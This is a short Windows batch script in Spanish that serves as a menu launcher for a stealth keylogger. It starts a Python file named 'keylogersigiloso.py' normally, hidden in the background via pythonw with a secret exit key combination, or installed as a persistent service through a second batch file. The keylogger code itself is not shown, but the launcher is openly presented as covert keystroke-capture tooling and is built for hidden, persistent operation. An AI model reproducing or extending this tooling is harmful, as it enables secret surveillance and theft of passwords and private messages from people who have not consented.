@echo off
chcp 65001 >nul
title Sistema de Monitoreo

echo ========================================
echo    SISTEMA KEYLOGGER STEALTH
echo ========================================
echo.
echo [1] Ejecutar normalmente
echo [2] Ejecutar en modo stealth  
echo [3] Instalar como servicio
echo [4] Salir
echo.
choice /c 1234 /n /m "Selecciona una opcion:"

if %errorlevel% equ 1 (
    echo Ejecutando en modo normal...
    python "keylogersigiloso.py"
) else if %errorlevel% equ 2 (
    echo Ejecutando en modo stealth...
    start /B pythonw "keylogersigiloso.py"
    echo Sistema ejecutandose en segundo plano.
    echo Combinacion de salida: CTRL + SHIFT + ALT + X
    timeout 5 >nul
) else if %errorlevel% equ 3 (
    echo Instalando como servicio...
    call "instalar modo sigiloso.bat"
) else (
    exit
)